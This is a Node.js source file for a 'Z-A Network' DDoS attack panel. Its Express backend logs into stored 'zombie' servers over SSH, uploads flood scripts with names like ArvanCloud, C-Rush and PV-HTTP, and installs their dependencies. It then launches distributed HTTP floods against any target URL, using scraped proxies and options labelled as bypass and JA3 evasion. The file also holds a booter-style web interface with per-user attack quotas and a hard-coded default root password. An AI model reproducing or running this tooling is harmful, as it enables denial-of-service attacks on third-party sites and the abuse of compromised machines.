/**
 * Z-A Network — Proxy-Enabled Multi-Zombie Attack Panel
 * Features: Live ProxyScrape API, Proxy Management, MagicUI-inspired UI, 3 Methods
 * Run: node hub.js
 * Dependencies: npm install express express-session body-parser ssh2 axios
 */

'use strict';

const express = require('express');
const session = require('express-session');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { Client } = require('ssh2');
const axios = require('axios');

const CONFIG = {
  PORT: process.env.PORT || 3000,
  SECRET_KEY: 'ZA-NETWORK-SECRET-6767',
  REMOTE_DIR: '/root/attack',
  SSH_TIMEOUT: 15000,
  PROXY_FILE: 'proxy.txt',
  BANNER_FILE: 'banner.txt',
  PROXY_API: 'https://cdn.jsdelivr.net/gh/proxyscrape/free-proxy-list@main/proxies/all/data.json',
};

const DATA_DIR = path.join(__dirname, 'data');
if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR);

const hashPass = (pass) => crypto.createHash('sha256').update(pass).digest('hex');

function loadDB(file, fallback) {
  const fp = path.join(DATA_DIR, file);
  if (fs.existsSync(fp)) { try { return JSON.parse(fs.readFileSync(fp, 'utf8')); } catch { } }
  fs.writeFileSync(fp, JSON.stringify(fallback, null, 2));
  return fallback;
}
function saveDB(file, data) {
  fs.writeFileSync(path.join(DATA_DIR, file), JSON.stringify(data, null, 2));
}

const db = {
  users: loadDB('users.json', { 
    'root': { username: 'root', password: hashPass('admin123'), role: 'owner', maxDuration: 0, maxZombies: 0, created: '2026-12-11' } 
  }),
  servers: loadDB('servers.json', []),
  sessions: {},
  history: loadDB('history.json', []),
  proxies: loadDB('proxies.json', { list: [], lastUpdated: 0 }),
};

const METHODS = [
  {
    id: 'arvancloud',
    name: 'ArvanCloud',
    file: 'ArvanCloud.js',
    deps: ['hpack'],
    needsBanner: true,
    build: (target, duration, proxy, threads, rate) =>
      `node ArvanCloud.js ${target} ${duration} ${proxy} ${threads} ${rate} -bypass -redirect -c`
  },
  {
    id: 'crush',
    name: 'C-Rush',
    file: 'c-rush.js',
    deps: ['colors', 'node-bash-title', 'hpack', 'axios'],
    needsBanner: false,
    build: (target, duration, proxy, threads, rate) =>
      `node c-rush.js ${target} ${duration} ${proxy} ${threads} ${rate} -c -h -v 2 -j 0.3`
  },
  {
    id: 'pvhttp',
    name: 'PV-HTTP',
    file: 'pv-http.js',
    deps: ['yargs', 'chalk@4', 'undici'],
    needsBanner: false,
    build: (target, duration, proxy, threads, rate) => {
      const mins = Math.max(1, Math.ceil(duration / 60));
      return `node pv-http.js --url ${target} --time ${mins} --conc ${threads} --attack none --adv-burst --adaptive-delay --ja3-evasion`;
    }
  }
];

const getMethod = id => METHODS.find(m => m.id === id);

function sshConnect(server) {
  return new Promise((resolve, reject) => {
    const conn = new Client();
    const timer = setTimeout(() => reject(new Error('SSH Timeout')), CONFIG.SSH_TIMEOUT);
    conn.on('ready', () => { clearTimeout(timer); resolve(conn); });
    conn.on('error', (e) => { clearTimeout(timer); reject(e); });
    conn.connect({
      host: server.host, port: server.port || 22,
      username: server.username, password: server.password,
      readyTimeout: CONFIG.SSH_TIMEOUT
    });
  });
}

function sshExec(conn, cmd) {
  return new Promise((resolve) => {
    conn.exec(cmd, (err, stream) => {
      if (err) return resolve({ out: '', err: err.message });
      let out = '', errOut = '';
      stream.on('data', d => out += d.toString());
      stream.stderr.on('data', d => errOut += d.toString());
      stream.on('close', () => resolve({ out, err: errOut }));
    });
  });
}

function sshUpload(conn, local, remote) {
  return new Promise((resolve, reject) => {
    conn.sftp((err, sftp) => {
      if (err) return reject(err);
      sftp.fastPut(local, remote, e => { try { sftp.end(); } catch {} e ? reject(e) : resolve(); });
    });
  });
}

function sshPutString(conn, content, remote) {
  const tmp = path.join(DATA_DIR, `.tmp_${Date.now()}_${Math.random().toString(36).slice(2)}`);
  fs.writeFileSync(tmp, content);
  return sshUpload(conn, tmp, remote).finally(() => { try { fs.unlinkSync(tmp); } catch {} });
}

async function ensureRemoteSetup(conn, methodId) {
  const method = getMethod(methodId);
  if (!method) throw new Error('Unknown method');
  await sshExec(conn, `mkdir -p ${CONFIG.REMOTE_DIR}`);

  const localMethod = path.join(__dirname, method.file);
  if (fs.existsSync(localMethod)) {
    const localHash = crypto.createHash('sha1').update(fs.readFileSync(localMethod)).digest('hex');
    const remoteHash = (await sshExec(conn, `sha1sum ${CONFIG.REMOTE_DIR}/${method.file} 2>/dev/null | awk '{print $1}'`)).out.trim();
    if (localHash !== remoteHash) await sshUpload(conn, localMethod, `${CONFIG.REMOTE_DIR}/${method.file}`);
  } else throw new Error(`Method file ${method.file} missing locally`);

  const localProxy = path.join(__dirname, CONFIG.PROXY_FILE);
  if (fs.existsSync(localProxy)) {
    const localHash = crypto.createHash('sha1').update(fs.readFileSync(localProxy)).digest('hex');
    const remoteHash = (await sshExec(conn, `sha1sum ${CONFIG.REMOTE_DIR}/${CONFIG.PROXY_FILE} 2>/dev/null | awk '{print $1}'`)).out.trim();
    if (localHash !== remoteHash) await sshUpload(conn, localProxy, `${CONFIG.REMOTE_DIR}/${CONFIG.PROXY_FILE}`);
  }

  if (method.needsBanner) {
    const bannerContent = '\n  Z-A NETWORK BANNER\n\n';
    await sshPutString(conn, bannerContent, `${CONFIG.REMOTE_DIR}/${CONFIG.BANNER_FILE}`);
  }

  const deps = method.deps.join(' ');
  const installCmd = `cd ${CONFIG.REMOTE_DIR} && { [ -f package.json ] || echo '{"name":"za-remote","private":true}' > package.json; npm install ${deps} --no-audit --no-fund --silent 2>&1 | tail -5; }`;
  const installRes = await sshExec(conn, installCmd);
  if (installRes.err && !installRes.err.includes('npm WARN')) throw new Error('npm install failed: ' + installRes.err.slice(0, 200));
  return true;
}

function getFreeZombies() {
  const busyIds = new Set(Object.values(db.sessions).filter(s => s.status === 'running' && s.serverId).map(s => s.serverId));
  return db.servers.filter(s => s.status !== 'offline' && !busyIds.has(s.id));
}
function getBusyZombieCount() {
  const busyIds = new Set(Object.values(db.sessions).filter(s => s.status === 'running' && s.serverId).map(s => s.serverId));
  return db.servers.filter(s => busyIds.has(s.id)).length;
}

async function launchOnZombie(server, methodId, target, duration, threads, rate) {
  const method = getMethod(methodId);
  if (!method) throw new Error('Invalid method');
  const conn = await sshConnect(server);
  try {
    await ensureRemoteSetup(conn, methodId);
    const cmd = method.build(target, duration, CONFIG.PROXY_FILE, threads, rate);
    const launchCmd = `cd ${CONFIG.REMOTE_DIR} && setsid ${cmd} < /dev/null > /tmp/za_atk_${server.id}_${Date.now()}.log 2>&1 & echo $!`;
    const res = await sshExec(conn, launchCmd);
    const pid = res.out.trim().split('\n').pop();
    if (!pid || isNaN(pid)) {
      const log = await sshExec(conn, `tail -20 /tmp/za_atk_${server.id}_*.log 2>/dev/null | tail -20`);
      throw new Error(`PID failed on ${server.host}: ${log.out.slice(0, 150)}`);
    }
    return { pid, serverId: server.id, serverName: server.name || server.host };
  } finally { conn.end(); }
}

async function stopZombieAttack(session) {
  if (!session.serverId || !session.pid) return;
  const server = db.servers.find(s => s.id === session.serverId);
  if (!server) return;
  try {
    const conn = await sshConnect(server);
    await sshExec(conn, `kill -9 ${session.pid} 2>/dev/null; pkill -9 -P ${session.pid} 2>/dev/null || true`);
    conn.end();
  } catch {}
}

// ── PROXY FUNCTIONS ─────────────────────────────────────────────────────
async function fetchLiveProxies() {
  try {
    const res = await axios.get(CONFIG.PROXY_API, { timeout: 20000 });
    const list = res.data.map(p => `${p.ip}:${p.port}`);
    const unique = [...new Set(list)];
    db.proxies.list = unique;
    db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies);
    fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), unique.join('\n'));
    return { success: true, count: unique.length };
  } catch (e) {
    return { success: false, error: e.message };
  }
}

// ── EXPRESS APP ──────────────────────────────────────────────────────────
const app = express();
app.use(bodyParser.json());
app.use(session({ secret: CONFIG.SECRET_KEY, resave: false, saveUninitialized: true, cookie: { maxAge: 24*60*60*1000 } }));

const requireAuth = (req, res, next) => req.session.user ? next() : res.status(401).json({ error: 'Unauthorized' });
const requireAdmin = (req, res, next) => {
  if (!req.session.user) return res.status(401).json({ error: 'Unauthorized' });
  if (req.session.user.role === 'owner' || req.session.user.role === 'admin') return next();
  res.status(403).json({ error: 'Admin access required' });
};

app.post('/api/login', (req, res) => {
  const { username, password } = req.body;
  const user = db.users[username];
  if (user && user.password === hashPass(password)) {
    req.session.user = { username: user.username, role: user.role, maxDuration: user.maxDuration, maxZombies: user.maxZombies || 0 };
    return res.json({ success: true, user: req.session.user });
  }
  res.status(401).json({ error: 'Invalid credentials' });
});
app.get('/api/logout', (req, res) => { req.session.destroy(); res.json({ success: true }); });
app.get('/api/me', requireAuth, (req, res) => res.json(req.session.user));

app.get('/api/stats', requireAuth, (req, res) => {
  const total = db.servers.length;
  const online = db.servers.filter(s => s.status !== 'offline').length;
  const busy = getBusyZombieCount();
  const free = online - busy;
  const activeAttacks = Object.values(db.sessions).filter(s => s.status === 'running').length;
  res.json({
    totalZombies: total, onlineZombies: online, busyZombies: busy, freeZombies: free,
    activeAttacks, totalProxies: db.proxies.list.length, lastProxyUpdate: db.proxies.lastUpdated,
    userLimits: req.session.user, history: db.history.slice(-10).reverse()
  });
});

app.get('/api/methods', requireAuth, (req, res) => res.json(METHODS.map(m => ({ id: m.id, name: m.name, file: m.file }))));

app.post('/api/attack', requireAuth, async (req, res) => {
  const { target, duration, method, threads, rate, zombieCount } = req.body;
  const user = req.session.user;
  if (!target || !duration) return res.status(400).json({ error: 'Target and duration required' });
  if (!getMethod(method)) return res.status(400).json({ error: 'Invalid method' });
  const count = Math.max(1, parseInt(zombieCount) || 1);
  if (user.maxZombies > 0 && count > user.maxZombies) return res.status(403).json({ error: `Max ${user.maxZombies} zombies per attack` });
  if (user.maxDuration > 0 && Number(duration) > user.maxDuration) return res.status(403).json({ error: `Max duration: ${user.maxDuration}s` });

  const free = getFreeZombies();
  if (free.length === 0) return res.status(400).json({ error: 'No free zombies' });
  if (free.length < count) return res.status(400).json({ error: `Not enough free zombies. Available: ${free.length}` });

  const selected = [...free].sort(() => Math.random() - 0.5).slice(0, count);
  const results = { success: [], failed: [] };
  const t = parseInt(threads) || 16, r = parseInt(rate) || 90;

  for (const server of selected) {
    try {
      const result = await launchOnZombie(server, method, target, parseInt(duration), t, r);
      const sessionId = `sess_${Date.now()}_${server.id.slice(-4)}`;
      db.sessions[sessionId] = { id: sessionId, target, method, duration: parseInt(duration), serverId: server.id, serverName: server.name || server.host, pid: result.pid, status: 'running', owner: user.username, startedAt: Date.now(), threads: t, rate: r };
      results.success.push({ sessionId, server: server.name || server.host });
    } catch (e) { results.failed.push({ server: server.name || server.host, error: e.message }); }
  }
  if (results.success.length > 0) {
    db.history.push({ method, target, duration: parseInt(duration), zombies: results.success.length, time: new Date().toISOString(), status: 'SUCCESS', user: user.username });
    saveDB('history.json', db.history);
  }
  res.json({ success: results.success.length > 0, message: `Launched on ${results.success.length}/${count} zombies`, launched: results.success.length, failed: results.failed.length, details: results });
});

app.post('/api/stop-all', requireAuth, async (req, res) => {
  const user = req.session.user;
  const running = Object.values(db.sessions).filter(s => s.status === 'running' && s.owner === user.username);
  let killed = 0;
  for (const s of running) { await stopZombieAttack(s); s.status = 'stopped'; s.stoppedAt = Date.now(); killed++; }
  res.json({ success: true, killed });
});

app.get('/api/servers', requireAuth, (req, res) => {
  const busyIds = new Set(Object.values(db.sessions).filter(s => s.status === 'running').map(s => s.serverId).filter(Boolean));
  res.json(db.servers.map(s => ({ id: s.id, name: s.name, host: s.host, port: s.port, status: s.status || 'online', busy: busyIds.has(s.id), activeAttacks: Object.values(db.sessions).filter(ss => ss.status === 'running' && ss.serverId === s.id).length })));
});
app.post('/api/servers', requireAdmin, (req, res) => {
  const { name, host, port, username, password } = req.body;
  const s = { id: 'srv_' + Date.now() + '_' + Math.random().toString(36).slice(2,6), name: name || host, host, port: port || 22, username, password, status: 'online', createdAt: Date.now() };
  db.servers.push(s); saveDB('servers.json', db.servers); res.json({ success: true, server: s });
});
app.delete('/api/servers/:id', requireAdmin, (req, res) => { db.servers = db.servers.filter(s => s.id !== req.params.id); saveDB('servers.json', db.servers); res.json({ success: true }); });

app.post('/api/servers/:id/test', requireAdmin, async (req, res) => {
  const server = db.servers.find(s => s.id === req.params.id);
  if (!server) return res.status(404).json({ error: 'Server not found' });
  try {
    const conn = await sshConnect(server);
    const r = await sshExec(conn, 'uptime && node -v');
    conn.end();
    server.status = 'online'; saveDB('servers.json', db.servers);
    res.json({ success: true, info: r.out.trim() });
  } catch (e) { server.status = 'offline'; saveDB('servers.json', db.servers); res.status(500).json({ error: e.message }); }
});

app.get('/api/users', requireAdmin, (req, res) => res.json(Object.values(db.users).map(u => ({ username: u.username, role: u.role, maxDuration: u.maxDuration, maxZombies: u.maxZombies || 0, created: u.created }))));
app.post('/api/users', requireAdmin, (req, res) => {
  const { username, password, role, maxDuration, maxZombies } = req.body;
  if (db.users[username]) return res.status(400).json({ error: 'Username exists' });
  db.users[username] = { username, password: hashPass(password), role: role || 'user', maxDuration: Number(maxDuration) || 60, maxZombies: Number(maxZombies) || 1, created: new Date().toISOString().split('T')[0] };
  saveDB('users.json', db.users); res.json({ success: true });
});
app.delete('/api/users/:username', requireAdmin, (req, res) => {
  if (req.params.username === 'root') return res.status(400).json({ error: 'Cannot delete root' });
  delete db.users[req.params.username]; saveDB('users.json', db.users); res.json({ success: true });
});

// ── PROXY API ROUTES ────────────────────────────────────────────────────
app.get('/api/proxies', requireAuth, (req, res) => {
  res.json({ list: db.proxies.list, count: db.proxies.list.length, lastUpdated: db.proxies.lastUpdated });
});
app.post('/api/proxies/scrape', requireAdmin, async (req, res) => {
  const result = await fetchLiveProxies();
  res.json(result);
});
app.post('/api/proxies/add', requireAdmin, (req, res) => {
  const { proxy } = req.body;
  if (!proxy || !proxy.includes(':')) return res.status(400).json({ error: 'Invalid proxy format (IP:PORT)' });
  if (!db.proxies.list.includes(proxy)) {
    db.proxies.list.push(proxy);
    db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies);
    fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  }
  res.json({ success: true, count: db.proxies.list.length });
});
app.delete('/api/proxies/:proxy', requireAdmin, (req, res) => {
  const proxy = decodeURIComponent(req.params.proxy);
  db.proxies.list = db.proxies.list.filter(p => p !== proxy);
  db.proxies.lastUpdated = Date.now();
  saveDB('proxies.json', db.proxies);
  fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  res.json({ success: true, count: db.proxies.list.length });
});

// ── FRONTEND (MagicUI Aesthetic) ────────────────────────────────────────
app.get('*', (req, res) => {
  res.send(`
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>Z-A Network | Attack Panel</title>
  <script src="https://cdn.tailwindcss.com"></script>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
  <style>
    body { font-family: 'Inter', sans-serif; background: #05050a; color: #f8fafc; }
    .glass { background: rgba(255,255,255,0.03); backdrop-filter: blur(16px); border: 1px solid rgba(255,255,255,0.06); }
    .glass-strong { background: rgba(255,255,255,0.06); backdrop-filter: blur(20px); border: 1px solid rgba(255,255,255,0.1); }
    .glow-border { position: relative; }
    .glow-border::before { content: ''; position: absolute; inset: -1px; border-radius: inherit; padding: 1px; background: linear-gradient(135deg, #6366f1, #a855f7, #ec4899, #6366f1); background-size: 300% 300%; animation: borderGlow 4s ease infinite; -webkit-mask: linear-gradient(#fff 0 0) content-box, linear-gradient(#fff 0 0); -webkit-mask-composite: xor; mask-composite: exclude; pointer-events: none; }
    @keyframes borderGlow { 0%,100% { background-position: 0% 50%; } 50% { background-position: 100% 50%; } }
    .btn-glow { box-shadow: 0 0 20px rgba(99,102,241,0.3), 0 0 60px rgba(99,102,241,0.1); transition: all 0.3s; }
    .btn-glow:hover { box-shadow: 0 0 30px rgba(99,102,241,0.5), 0 0 80px rgba(99,102,241,0.2); transform: translateY(-2px); }
    .stat-card { transition: all 0.3s; }
    .stat-card:hover { transform: translateY(-4px); box-shadow: 0 20px 40px -12px rgba(99,102,241,0.15); }
    .fade-in { animation: fadeIn 0.4s ease; }
    @keyframes fadeIn { from { opacity: 0; transform: translateY(12px); } to { opacity: 1; transform: translateY(0); } }
    .marquee { animation: marquee 20s linear infinite; }
    @keyframes marquee { 0% { transform: translateX(0); } 100% { transform: translateX(-50%); } }
  </style>
</head>
<body class="h-screen overflow-hidden flex">

  <div id="login-screen" class="fixed inset-0 bg-[#05050a] flex items-center justify-center z-[999]">
    <div class="glass-strong rounded-3xl p-12 w-full max-w-md text-center glow-border">
      <svg width="64" height="64" viewBox="0 0 100 100" fill="none" class="mx-auto mb-6">
        <path d="M20 20H80L30 80H80" stroke="url(#grad)" stroke-width="12" stroke-linecap="round" stroke-linejoin="round"/>
        <defs><linearGradient id="grad" x1="0" y1="0" x2="1" y2="1"><stop offset="0%" stop-color="#6366f1"/><stop offset="100%" stop-color="#a855f7"/></linearGradient></defs>
      </svg>
      <h1 class="text-2xl font-extrabold mb-8">Z-A <span class="text-indigo-400">Network</span></h1>
      <input type="text" id="login-user" placeholder="Username" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-4 text-white outline-none focus:border-indigo-500 transition">
      <input type="password" id="login-pass" placeholder="Password" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-6 text-white outline-none focus:border-indigo-500 transition">
      <button onclick="login()" class="btn-glow w-full bg-indigo-600 hover:bg-indigo-500 text-white font-semibold py-3 rounded-xl transition">Sign In</button>
      <p id="login-err" class="text-red-400 mt-4 text-sm hidden"></p>
    </div>
  </div>

  <div id="app" class="hidden w-full h-full flex">
    <aside class="w-[260px] glass-strong border-r border-white/5 flex flex-col transition-all duration-300" id="sidebar">
      <div class="p-6 flex items-center gap-3 border-b border-white/5">
        <svg width="28" height="28" viewBox="0 0 100 100" fill="none"><path d="M20 20H80L30 80H80" stroke="#6366f1" stroke-width="12" stroke-linecap="round" stroke-linejoin="round"/></svg>
        <span class="text-lg font-bold">Z-A <span class="text-indigo-400">Network</span></span>
      </div>
      <nav class="p-4 flex flex-col gap-1.5 flex-1">
        <div class="nav-item active flex items-center gap-3 px-4 py-3 rounded-xl cursor-pointer text-slate-400 font-medium transition hover:bg-white/5" onclick="nav('dashboard', this)">📊 Dashboard</div>
        <div class="nav-item flex items-center gap-3 px-4 py-3 rounded-xl cursor-pointer text-slate-400 font-medium transition hover:bg-white/5" onclick="nav('attack', this)">⚡ Attack Control</div>
        <div class="nav-item admin-only hidden flex items-center gap-3 px-4 py-3 rounded-xl cursor-pointer text-slate-400 font-medium transition hover:bg-white/5" onclick="nav('servers', this)">📡 Zombie Network</div>
        <div class="nav-item admin-only hidden flex items-center gap-3 px-4 py-3 rounded-xl cursor-pointer text-slate-400 font-medium transition hover:bg-white/5" onclick="nav('proxies', this)">🌐 Proxy Manager</div>
        <div class="nav-item admin-only hidden flex items-center gap-3 px-4 py-3 rounded-xl cursor-pointer text-slate-400 font-medium transition hover:bg-white/5" onclick="nav('users', this)">👥 Users</div>
        <div class="nav-item flex items-center gap-3 px-4 py-3 rounded-xl cursor-pointer text-slate-400 font-medium transition hover:bg-white/5" onclick="nav('history', this)">📜 History</div>
      </nav>
    </aside>

    <main class="flex-1 flex flex-col overflow-hidden">
      <header class="h-[70px] glass-strong border-b border-white/5 flex items-center justify-between px-6">
        <button onclick="document.getElementById('sidebar').classList.toggle('!w-0');document.getElementById('sidebar').classList.toggle('overflow-hidden')" class="text-2xl text-slate-400 hover:text-white transition">☰</button>
        <div class="flex items-center gap-4">
          <span id="top-username" class="font-semibold"></span>
          <span id="top-role" class="text-xs font-bold uppercase bg-indigo-500/15 text-indigo-400 px-3 py-1 rounded-full"></span>
          <button onclick="logout()" class="bg-red-600 hover:bg-red-500 text-white text-sm font-semibold px-4 py-2 rounded-lg transition">Logout</button>
        </div>
      </header>

      <div class="flex-1 overflow-y-auto p-8">

        <!-- Dashboard -->
        <div id="page-dashboard" class="content fade-in">
          <h2 class="text-2xl font-bold mb-6">Network Overview</h2>
          <div class="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-6 mb-8">
            <div class="glass rounded-2xl p-6 stat-card"><p class="text-sm text-slate-400 mb-2">Total Zombies</p><p class="text-3xl font-bold" id="s-total">0</p></div>
            <div class="glass rounded-2xl p-6 stat-card"><p class="text-sm text-slate-400 mb-2">Online</p><p class="text-3xl font-bold text-emerald-400" id="s-online">0</p></div>
            <div class="glass rounded-2xl p-6 stat-card"><p class="text-sm text-slate-400 mb-2">Busy (Attacking)</p><p class="text-3xl font-bold text-amber-400" id="s-busy">0</p></div>
            <div class="glass rounded-2xl p-6 stat-card"><p class="text-sm text-slate-400 mb-2">Free</p><p class="text-3xl font-bold text-emerald-400" id="s-free">0</p></div>
          </div>
          <div class="grid grid-cols-1 md:grid-cols-2 gap-6">
            <div class="glass rounded-2xl p-6">
              <h3 class="font-bold mb-4">Your Limits</h3>
              <p class="text-slate-400 mb-2">Max Duration: <strong class="text-white" id="lim-dur"></strong></p>
              <p class="text-slate-400">Max Zombies per Attack: <strong class="text-white" id="lim-zombie"></strong></p>
            </div>
            <div class="glass rounded-2xl p-6">
              <h3 class="font-bold mb-4">Proxy Pool</h3>
              <p class="text-slate-400 mb-2">Total Proxies: <strong class="text-indigo-400" id="s-proxies"></strong></p>
              <p class="text-slate-400 text-sm">Last Updated: <span id="proxy-updated"></span></p>
            </div>
          </div>
        </div>

        <!-- Attack Panel -->
        <div id="page-attack" class="content hidden fade-in">
          <h2 class="text-2xl font-bold mb-6">Attack Control</h2>
          <div class="glass rounded-2xl p-8 max-w-xl">
            <div class="mb-5">
              <label class="block text-sm text-slate-400 mb-2 font-medium">Attack Method</label>
              <select id="atk-method" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 text-white outline-none focus:border-indigo-500 transition">
                <option value="arvancloud">ArvanCloud (L7 + JS Bypass)</option>
                <option value="crush">C-Rush (H1 + H2 Mixed)</option>
                <option value="pvhttp">PV-HTTP (JA3 Evasion)</option>
              </select>
            </div>
            <div class="mb-5">
              <label class="block text-sm text-slate-400 mb-2 font-medium">Target URL / IP</label>
              <input type="text" id="atk-target" placeholder="https://example.com" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 text-white outline-none focus:border-indigo-500 transition">
            </div>
            <div class="grid grid-cols-2 gap-4 mb-5">
              <div>
                <label class="block text-sm text-slate-400 mb-2 font-medium">Threads / Zombie</label>
                <input type="number" id="atk-threads" value="16" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 text-white outline-none focus:border-indigo-500 transition">
              </div>
              <div>
                <label class="block text-sm text-slate-400 mb-2 font-medium">Rate / Zombie</label>
                <input type="number" id="atk-rate" value="90" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 text-white outline-none focus:border-indigo-500 transition">
              </div>
            </div>
            <div class="mb-5">
              <label class="block text-sm text-slate-400 mb-2 font-medium">Duration (Seconds)</label>
              <input type="number" id="atk-duration" value="60" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 text-white outline-none focus:border-indigo-500 transition">
            </div>
            <div class="mb-6">
              <label class="flex justify-between text-sm text-slate-400 mb-2 font-medium"><span>Zombies to Use</span><span id="zombie-avail" class="text-emerald-400">0 free</span></label>
              <input type="number" id="atk-zombies" value="1" min="1" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 text-white outline-none focus:border-indigo-500 transition">
              <p class="text-xs text-slate-500 mt-2">Select how many zombies to attack with simultaneously</p>
            </div>
            <button onclick="startAttack()" class="btn-glow w-full bg-indigo-600 hover:bg-indigo-500 text-white font-semibold py-3 rounded-xl transition">🚀 Launch Distributed Attack</button>
            <div id="atk-result" class="mt-5 text-sm"></div>
          </div>
        </div>

        <!-- Zombie Network -->
        <div id="page-servers" class="content hidden fade-in">
          <div class="flex justify-between items-center mb-6">
            <h2 class="text-2xl font-bold">Zombie Network</h2>
            <button onclick="document.getElementById('modal-server').classList.add('!flex')" class="btn-glow bg-indigo-600 hover:bg-indigo-500 text-white font-semibold px-5 py-2.5 rounded-xl transition">+ Add Zombie</button>
          </div>
          <div class="glass rounded-2xl overflow-hidden">
            <table class="w-full text-left">
              <thead class="bg-white/5"><tr><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Name</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">IP</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Port</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Status</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Usage</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Actions</th></tr></thead>
              <tbody id="servers-table"></tbody>
            </table>
          </div>
        </div>

        <!-- Proxy Manager -->
        <div id="page-proxies" class="content hidden fade-in">
          <div class="flex justify-between items-center mb-6">
            <h2 class="text-2xl font-bold">Proxy Manager</h2>
            <div class="flex gap-3">
              <button onclick="scrapeProxies()" class="btn-glow bg-indigo-600 hover:bg-indigo-500 text-white font-semibold px-5 py-2.5 rounded-xl transition">🌐 Scrape Live Proxies</button>
              <button onclick="document.getElementById('modal-proxy').classList.add('!flex')" class="bg-white/10 hover:bg-white/20 text-white font-semibold px-5 py-2.5 rounded-xl transition">+ Add Proxy</button>
            </div>
          </div>
          <div class="glass rounded-2xl p-6 mb-6">
            <div class="flex justify-between items-center">
              <div><p class="text-slate-400 text-sm">Total Proxies in Pool</p><p class="text-3xl font-bold text-indigo-400" id="proxy-count">0</p></div>
              <div class="text-right"><p class="text-slate-400 text-sm">Last Updated</p><p class="text-sm font-medium" id="proxy-last-update">Never</p></div>
            </div>
          </div>
          <div class="glass rounded-2xl overflow-hidden max-h-[500px] overflow-y-auto">
            <table class="w-full text-left">
              <thead class="bg-white/5 sticky top-0"><tr><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Proxy (IP:PORT)</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Actions</th></tr></thead>
              <tbody id="proxy-table"></tbody>
            </table>
          </div>
        </div>

        <!-- Users -->
        <div id="page-users" class="content hidden fade-in">
          <div class="flex justify-between items-center mb-6">
            <h2 class="text-2xl font-bold">User Management</h2>
            <button onclick="document.getElementById('modal-user').classList.add('!flex')" class="btn-glow bg-indigo-600 hover:bg-indigo-500 text-white font-semibold px-5 py-2.5 rounded-xl transition">+ Create User</button>
          </div>
          <div class="glass rounded-2xl overflow-hidden">
            <table class="w-full text-left">
              <thead class="bg-white/5"><tr><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Username</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Role</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Max Duration</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Max Zombies</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Actions</th></tr></thead>
              <tbody id="users-table"></tbody>
            </table>
          </div>
        </div>

        <!-- History -->
        <div id="page-history" class="content hidden fade-in">
          <h2 class="text-2xl font-bold mb-6">Attack History</h2>
          <div class="glass rounded-2xl overflow-hidden">
            <table class="w-full text-left">
              <thead class="bg-white/5"><tr><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">User</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Method</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Target</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Zombies</th><th class="px-6 py-4 text-xs font-bold uppercase text-slate-400 tracking-wider">Time</th></tr></thead>
              <tbody id="history-table"></tbody>
            </table>
          </div>
        </div>

      </div>
    </main>
  </div>

  <!-- Modals -->
  <div id="modal-server" class="hidden fixed inset-0 bg-black/80 backdrop-blur-md items-center justify-center z-[1000]">
    <div class="glass-strong rounded-2xl p-8 w-full max-w-md glow-border">
      <h3 class="text-xl font-bold mb-6">Add Zombie Node</h3>
      <input type="text" id="srv-name" placeholder="Name" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500">
      <input type="text" id="srv-host" placeholder="IP Address" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500">
      <input type="number" id="srv-port" value="22" placeholder="Port" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500">
      <input type="text" id="srv-user" value="root" placeholder="Username" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500">
      <input type="password" id="srv-pass" placeholder="Password" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-6 text-white outline-none focus:border-indigo-500">
      <div class="flex gap-3">
        <button onclick="addServer()" class="flex-1 bg-indigo-600 hover:bg-indigo-500 text-white font-semibold py-3 rounded-xl transition">Save</button>
        <button onclick="document.getElementById('modal-server').classList.remove('!flex')" class="flex-1 bg-red-600 hover:bg-red-500 text-white font-semibold py-3 rounded-xl transition">Cancel</button>
      </div>
    </div>
  </div>

